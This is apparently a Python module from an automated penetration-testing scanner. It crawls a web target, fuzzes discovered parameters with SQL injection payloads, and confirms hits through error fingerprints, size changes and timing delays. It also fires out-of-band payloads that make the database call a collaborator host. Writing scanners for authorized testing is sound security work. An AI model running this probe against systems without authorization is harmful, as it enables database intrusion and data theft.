"""Fuzzed SQLi probe: 34 payloads against crawler-discovered query endpoints.

Replaces the single-payload SQLi pattern. Two-phase shape:

  1. Run the crawler to discover endpoints with query parameters
     (forms with method=get, /search-style paths, OpenAPI definitions).
  2. For each (endpoint, parameter) pair, fuzz the 34 SQLi payloads
     using `payloads.library.fuzz()`. Detection predicate compares
     baseline body to attack body for size deltas, error fingerprints,
     and time-based delays.

Where the original `web.search_sqli_get` probe sent ONE UNION payload
against ONE hardcoded path (/rest/products/search), this probe sends
34 against every discovered query-parameterized endpoint. Expected uplift
on Juice Shop: 1 critical -> 4 to 8 criticals across multiple endpoints.

Detection signals:
  - Response-size delta >= 2.5x baseline (UNION leaked rows)
  - Body contains canonical SQL error markers (SQLite, Postgres, MySQL,
    MSSQL) that didn't appear in baseline
  - Response time delta >= 4 seconds vs baseline (time-based blind)
"""
from __future__ import annotations

import asyncio
import html
import logging
import re
import time
from typing import Any
from urllib.parse import quote

import aiohttp

from engine.probes import ProbeContext, registry
from engine.probes._safety import fuzz_timeout_s
from engine.probes.payloads.library import SQLI_PAYLOADS, fuzz
from engine.probes.primitives import _session_extras, http_get
from engine.probes.recon.crawler import path_param_templates, run_crawler
from engine.probes.web._shared import (
    SendClock,
    changes_state,
    crawled_links,
    credential_for,
    fresh,
    linked_params,
    named_page_params,
    payload_template,
    query_templates,
    strip_payload,
)

logger = logging.getLogger("zidonghua-shentou.probes.web.sqli_fuzz")

SQL_ERROR_MARKERS: tuple[str, ...] = (
    # SQLite
    "SQLITE_ERROR",
    "SQLite/JDBCDriver",
    "sqlite3.OperationalError",
    "no such column",
    "syntax error near",
    '": syntax error',  # near "1": syntax error
    "&quot;: syntax error",
    "&#34;: syntax error",
    "unrecognized token:",
    "SELECTs to the left and right of UNION",
    # Postgres. Not the bare name: a search for our payload also finds pages about databases.
    "PostgreSQL query failed",
    "org.postgresql.",
    "PSQLException",
    "ERROR: syntax error",
    "syntax error at or near",
    "unterminated quoted string",
    "pg_query()",
    # MySQL / MariaDB
    "You have an error in your SQL syntax",
    "MySQL server version",
    "mysqli_",
    "Warning: mysql_",
    # MSSQL
    "OLE DB Provider for",
    "[ODBC ",
    "Unclosed quotation mark",
    "Incorrect syntax near",
    # Oracle
    "quoted string not properly terminated",
    "SQL command not properly ended",
    # Generic
    "SQLException:",
    "SQLSyntaxErrorException",
)

DEFAULT_QUERY_PARAMS: tuple[str, ...] = (
    "q",
    "query",
    "search",
    "id",
    "name",
    "user",
    "username",
    "email",
    "category",
    "filter",
    "sort",
    "order",
)


def _sql_error_in(body: str, baseline: str) -> bool:
    """True when an SQL error fingerprint appears in body but not baseline."""
    body_lc = body.lower()
    base_lc = baseline.lower()
    for marker in SQL_ERROR_MARKERS:
        m_lc = marker.lower()
        if m_lc in body_lc and m_lc not in base_lc:
            return True
    return False


_UNION_LEAK_MARKERS: tuple[str, ...] = (
    # Sequential numeric leakage from UNION SELECT 1,2,3,4...
    '"name":"2"',
    '"name":"1"',
    '"description":"3"',
    '"description":"2"',
    '"price":4',
    '"price":3',
    '"image":6',
    '"image":5',
    # Sequential string leakage
    '"1","2","3"',
    '"1","2","3","4"',
)


def _size_jump(size: int, other: int) -> bool:
    """True when ``size`` is far larger or smaller than ``other``, and not empty."""
    ratio = size / max(other, 1)
    return ratio >= 2.5 or (ratio <= 0.4 and size > 0)


def _make_detect_fn(size_only: set[str] | None = None):
    """Build a detect_fn that captures size + error + UNION leakage signals.

    Three positive signals on attack response:
      1. SQL error fingerprint not present in baseline -> error-based SQLi
      2. UNION leak markers present (sequential 1,2,3 leaking into product fields)
      3. Response size differs from baseline by >= 2.5x in either direction
         (Juice Shop's UNION returns SMALLER body when bypass succeeds)

    Payloads that hit on the third signal alone are added to ``size_only``: a
    search term that matches nothing changes the size as well, so those still
    need ``_confirm_size_hit``.
    """
    def detect(status: int, _headers: dict[str, str], body: str, baseline: str, payload: str = "") -> bool:
        if status == 0:
            return False
        if _sql_error_in(body, baseline):
            return True
        # UNION leakage: sequential ints/strings in response body
        for marker in _UNION_LEAK_MARKERS:
            if marker in body and marker not in baseline:
                return True
        # Size delta in either direction (UNION can shrink or grow the body).
        # First discount any reflection of the injected payload: an endpoint
        # that merely echoes a long payload back (raw or HTML-escaped) inflates
        # the body with no SQL involved, which would otherwise read as leaked
        # rows. Real UNION leakage adds data that ISN'T our payload, so it
        # survives this subtraction.
        if status == 200 and baseline:
            effective = body
            if payload:
                for form in (payload, html.escape(payload)):
                    effective = effective.replace(form, "")
            if _size_jump(len(effective), len(baseline)):
                if size_only is not None:
                    size_only.add(payload)
                return True
        return False
    return detect


# A plain word no table holds: what the page does with it is not SQL.
_NO_MATCH_TERM = "ptainomatchterm"
_MAX_SIZE_RECHECKS = 3


def _false_twin(payload: str) -> str | None:
    """The payload with its always-true condition made false, or None when it has none."""
    for true, false in (("'1'='1", "'1'='2"), ("1=1", "1=2")):
        if true in payload:
            return payload.replace(true, false, 1)
    return None


async def _confirm_size_hit(
    ctx: ProbeContext, url_template: str, rows: list[dict[str, Any]], headers: dict[str, str] | None,
) -> dict[str, Any] | None:
    """The first row whose size only SQL explains, else None.

    The empty term is asked three times, so a page that changes by itself is dropped,
    and a term without SQL once, so a page that shrinks to "no results" is too.
    Many searches list everything for the empty term, as an always-true payload
    does, so a row equal to that counts when its false twin gets something else.
    The words of the payload alone must not do the same: a page that reads "1" out
    of "1 AND 1=1", or lists every article with one of the words, runs no SQL.
    """
    async def ask(value: str) -> tuple[int, int]:
        status, _, body = await http_get(ctx.session, url_template.replace("{payload}", quote(value, safe="")), headers=fresh(headers))
        return status, len(strip_payload(body, value) if value else body)

    plain, second, third, no_match = [(await ask(value))[1] for value in ("", "", "", _NO_MATCH_TERM)]
    if max(plain, second, third) - min(plain, second, third) > max(20, plain // 20):
        return None
    left = [row for row in rows if row["status"] == 200 and _size_jump(row["body_size"], no_match)]
    left.sort(key=lambda row: _false_twin(row["payload"]) is None)
    for row in left[:_MAX_SIZE_RECHECKS]:
        status, size = await ask(row["payload"])
        if status != 200 or not _size_jump(size, no_match):
            continue
        words = " ".join(re.findall(r"\w+", row["payload"]))
        if not _size_jump(size, (await ask(words))[1]):
            continue
        twin = _false_twin(row["payload"])
        if _size_jump(size, plain) or (twin and _size_jump(size, (await ask(twin))[1])):
            return row
    return None


# SLEEP(5), pg_sleep(5) and WAITFOR DELAY '0:0:5' of the payload library.
_DELAY_RE = re.compile(r"(SLEEP\(|DELAY '0:0:)5", re.IGNORECASE)
_DELAY_S = 4.0
_DELAY_TIMEOUT = aiohttp.ClientTimeout(total=12)


async def _confirm_delay(
    ctx: ProbeContext, url_template: str, rows: list[dict[str, Any]], headers: dict[str, str] | None,
) -> dict[str, Any] | None:
    """The first row whose wait the database makes, else None.

    The same payload with a delay of zero has to come back at once, before and
    after it, so a slow or busy server does not count.
    """
    async def waited(payload: str) -> float:
        clock: Any = SendClock(ctx.session)
        await http_get(clock, url_template.replace("{payload}", quote(payload, safe="")), headers=fresh(headers), timeout=_DELAY_TIMEOUT)
        return time.monotonic() - clock.sent if clock.sent is not None else 0.0

    slow = [row for row in rows if row.get("elapsed", 0.0) >= _DELAY_S and _DELAY_RE.search(row["payload"])]
    for row in slow[:_MAX_SIZE_RECHECKS]:
        at_once = _DELAY_RE.sub(r"\g<1>0", row["payload"])
        if await waited(at_once) < _DELAY_S / 2 and await waited(row["payload"]) >= _DELAY_S and await waited(at_once) < _DELAY_S / 2:
            return {**row, "body_snippet": f"the answer takes {row['elapsed']:.1f}s, and comes at once with a delay of 0 in the same payload"}
    return None


# Total candidate cap to bound runtime; a slice is reserved for path-positional
# templates so query-param expansion can't crowd out path-segment SQLi.
_TOTAL_CAP = 25
_PATH_RESERVED_SLOTS = 6

SEARCH_PATH_HINTS: tuple[str, ...] = (
    "/search",
    "search/",
    "/lookup",
    "/find",
    "/query",
    "/rest/products",
    "/api/products",
)

# Known SQLi-prone endpoint patterns; always probed regardless of crawl results.
ALWAYS_PROBED_TEMPLATES: tuple[str, ...] = (
    "/rest/products/search?q={payload}",
    "/rest/products/search?query={payload}",
    "/api/products/search?q={payload}",
    "/search?q={payload}",
    "/search?query={payload}",
    "/api/users?email={payload}",
    "/api/Users?email={payload}",
    "/api/search?q={payload}",
    "/api/search?query={payload}",
    "/api/lookup?q={payload}",
    "/api/find?q={payload}",
)


def _candidate_query_endpoints(
    crawl, ctx_candidate_endpoints: tuple[str, ...] = (),
) -> list[tuple[str, str]]:
    """Build (path_template_with_placeholder, param_name) candidates.

    The ALWAYS_PROBED list takes priority so canonical SQLi targets like
    /rest/products/search?q=... never get pushed off by the runtime cap.
    Then the parameters the target names itself: those in discovered and
    crawled links, and the fields of forms with GET method. Then every
    common query param, guessed for ctx.candidate_endpoints (paths seeded by
    web.api_path_discovery in the three-pass orchestrator) and for crawled
    paths matching search-shape heuristics. Total cap of 25 to bound runtime.
    """
    candidates: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()

    # 1. Always-probed canonical templates first
    for tpl in ALWAYS_PROBED_TEMPLATES:
        path = tpl.split("?", 1)[0]
        param = tpl.split("?", 1)[1].split("=", 1)[0]
        key = (path, param)
        if key not in seen:
            seen.add(key)
            candidates.append((tpl, param))

    # 2. The parameters the links have. Guessed names come last: 12 of them for
    # one path and the cap leaves room for no other page.
    links = crawled_links(crawl)
    for template, param in [*linked_params(ctx_candidate_endpoints, SEARCH_PATH_HINTS), *linked_params(links, SEARCH_PATH_HINTS)]:
        key = (template.split("?", 1)[0], param)
        if key not in seen:
            seen.add(key)
            candidates.append((template, param))

    # 3. Forms with GET method
    for form in crawl.forms:
        action = form.get("action") or "/"
        if (form.get("method") or "get").lower() != "get" or changes_state(action):
            continue
        for field in form.get("fields") or []:
            param = field if isinstance(field, str) else field.get("name", "")
            if not param:
                continue
            template = payload_template(action, param)
            key = (action.split("?", 1)[0], param)
            if key not in seen:
                seen.add(key)
                candidates.append((template, param))

    # 4. Every common query param for ctx.candidate_endpoints (e.g. /api/search
    # behind auth that the crawler can't reach), then for crawled paths that
    # contain a search-shape hint.
    for path in [*ctx_candidate_endpoints, *(link for link in links if any(h in link.lower() for h in SEARCH_PATH_HINTS))]:
        if not path:
            continue
        for template, param in query_templates(path, DEFAULT_QUERY_PARAMS):
            key = (path.split("?", 1)[0], param)
            if key not in seen:
                seen.add(key)
                candidates.append((template, param))

    # 5. Path-parameter positions. For concrete REST paths (ctx candidates +
    # crawler-discovered), rewrite each id-like segment with {payload}. The
    # empty param signals "this is a path-positional template" to _emit; the
    # boolean-blind oracle re-proves it from the url_template alone. Bounded by
    # path_param_templates so a long path can't explode the request budget.
    path_candidates: list[tuple[str, str]] = []
    for tpl in path_param_templates([*ctx_candidate_endpoints, *links]):
        key = (tpl, "")
        if key not in seen:
            seen.add(key)
            path_candidates.append((tpl, ""))

    # Reserve slots so query expansion can't starve path-positional SQLi out of
    # the 25-cap. Path candidates are already bounded by path_param_templates.
    if not path_candidates:
        return candidates[:_TOTAL_CAP]
    reserved = min(len(path_candidates), _PATH_RESERVED_SLOTS)
    head = candidates[: _TOTAL_CAP - reserved]
    return (head + path_candidates)[:_TOTAL_CAP]


def _emit(
    target: str, payload: str, evidence: str,
    url_template: str | None = None, param: str | None = None,
) -> dict[str, Any]:
    finding = {
        "title": f"SQL injection on {target} via fuzzed payload",
        "severity": "critical",
        "category": "injection",
        "target": target,
        "evidence": f"payload={payload[:80]} :: {evidence[:200]}",
        "bug_class": "sqli",
        "remediation": "Use parameterized queries; never interpolate user input into SQL.",
    }
    # Boolean-blind re-proof: the verifier injects an OR 1=1 / OR 1=2 pair into
    # this parameter and confirms only the TRUE one leaks rows (engine.oracles).
    if url_template and "{payload}" in url_template:
        finding["verification_recipe"] = {
            "oracle": "sqli_boolean_blind",
            "url_template": url_template,
            "param": param or "",
        }
    return finding


@registry.probe(
    name="web.sqli_fuzz",
    bug_class="sqli",
    severity_max="critical",
    owasp="A03:2021",
    runtime_budget_s=30.0,
    tags=("anonymous", "high-roi", "fuzzing", "uses-crawler"),
    requires_auth=False,
)
async def probe_sqli_fuzz(ctx: ProbeContext) -> list[dict[str, Any]]:
    """Crawler-driven 34-payload SQLi fuzz across query parameters."""
    findings: list[dict[str, Any]] = []
    seen_targets: set[str] = set()
    extra = credential_for(ctx)

    # Phase 1: discover endpoints. Forward captured_auth so the crawler
    # surfaces routes that 401 anonymously (e.g. /api/search behind login).
    try:
        crawl = await run_crawler(
            ctx.session, ctx.base, auth_headers=extra or None,
        )
    except Exception as exc:  # noqa: BLE001
        logger.warning("crawler failed during sqli_fuzz: %s", exc)
        return findings

    candidates = _candidate_query_endpoints(
        crawl, tuple(ctx.candidate_endpoints or ()),
    )
    candidates = list(dict.fromkeys([*named_page_params(ctx), *candidates]))
    if not candidates:
        return findings

    base = ctx.base.rstrip("/")

    # Phase 4 (OOB): pull engagement_id so we can park pending OOB rows.
    # When OOB is disabled or no engagement is active, the helper returns
    # an empty FQDN and we skip the OOB code path silently.
    extras = _session_extras(ctx.session) or {}
    engagement_id = extras.get("engagement_id", "")

    # Phase 2: fuzz each candidate. param is part of the candidate tuple
    # but not used directly here (it's already embedded in path_template).
    for path_template, _param in candidates:
        url_template = (
            path_template
            if path_template.startswith(("http://", "https://"))
            else base + path_template
        )
        target_id = url_template.split("?", 1)[0]
        if target_id in seen_targets:
            continue
        extra = credential_for(ctx, url_template)
        size_only: set[str] = set()
        detect = _make_detect_fn(size_only)

        try:
            results = await asyncio.wait_for(
                fuzz(
                    ctx.session,
                    url_template,
                    SQLI_PAYLOADS,
                    detect,
                    concurrency=6,
                    headers=extra or None,
                ),
                timeout=fuzz_timeout_s(12, len(SQLI_PAYLOADS), _session_extras(ctx.session)),
            )
        except asyncio.TimeoutError:
            logger.warning("sqli_fuzz hit its per-endpoint time limit on %s; that endpoint is untested", target_id)
            continue
        except Exception as exc:  # noqa: BLE001
            logger.debug("fuzz error on %s: %s", target_id, exc)
            continue

        # Emit one finding per endpoint where ANY payload hit, not 34 per endpoint
        hits = [r for r in results if r.get("hit")]
        best = next((r for r in hits if r["payload"] not in size_only), None)
        if best is None and hits:
            best = await _confirm_size_hit(ctx, url_template, results, extra or None)
        if best is None:
            best = await _confirm_delay(ctx, url_template, results, extra or None)
        if best is not None:
            seen_targets.add(target_id)
            findings.append(
                _emit(
                    target_id,
                    best["payload"],
                    best.get("body_snippet", "")[:200],
                    url_template=url_template,
                    param=_param,
                )
            )

        # Phase 4: blind SQLi OOB probe per endpoint. Fires the curated
        # per-DBMS payloads (MySQL LOAD_FILE UNC, Postgres COPY PROGRAM,
        # MSSQL xp_dirtree, Oracle UTL_HTTP) against the URL template,
        # ringing the collaborator if any backend executes them. poll_oob
        # materializes a confirmed finding when the interaction arrives.
        if engagement_id:
            try:
                from engine.oob.payloads import sqli_oob_payloads
                from engine.oob.registry import register_oob_probe

                template = {
                    "title": f"Blind SQL injection (OOB confirmed) on {target_id}",
                    "severity": "critical",
                    "category": "sqli",
                    "target": target_id,
                    "cwe_id": "CWE-89",
                    "owasp_category": "A03:2021",
                    "evidence": (
                        "Server executed an out-of-band SQLi payload — "
                        "DB-side callback to the collaborator confirms "
                        "code execution in the SQL context."
                    ),
                    "bug_class": "sqli",
                    "remediation": (
                        "Use parameterized queries; never concatenate "
                        "user input into SQL. Drop xp_cmdshell / "
                        "UTL_HTTP / COPY ... PROGRAM privileges from "
                        "the app's DB role."
                    ),
                }
                fqdn = await register_oob_probe(
                    engagement_id=engagement_id,
                    probe_name="web.sqli_fuzz",
                    target=target_id,
                    finding_template=template,
                )
                if fqdn:
                    for payload in sqli_oob_payloads(fqdn):
                        attack_url = url_template.replace(
                            "{payload}", quote(payload, safe=""),
                        )
                        try:  # noqa: SIM105 — broad catch is intentional in probe-edge code
                            await asyncio.wait_for(
                                http_get(ctx.session, attack_url, headers=extra or None),
                                timeout=6,
                            )
                        except (asyncio.TimeoutError, Exception):  # noqa: BLE001
                            pass
            except Exception as exc:  # noqa: BLE001
                logger.debug("OOB SQLi fire failed on %s: %s", target_id, exc)

    return findings
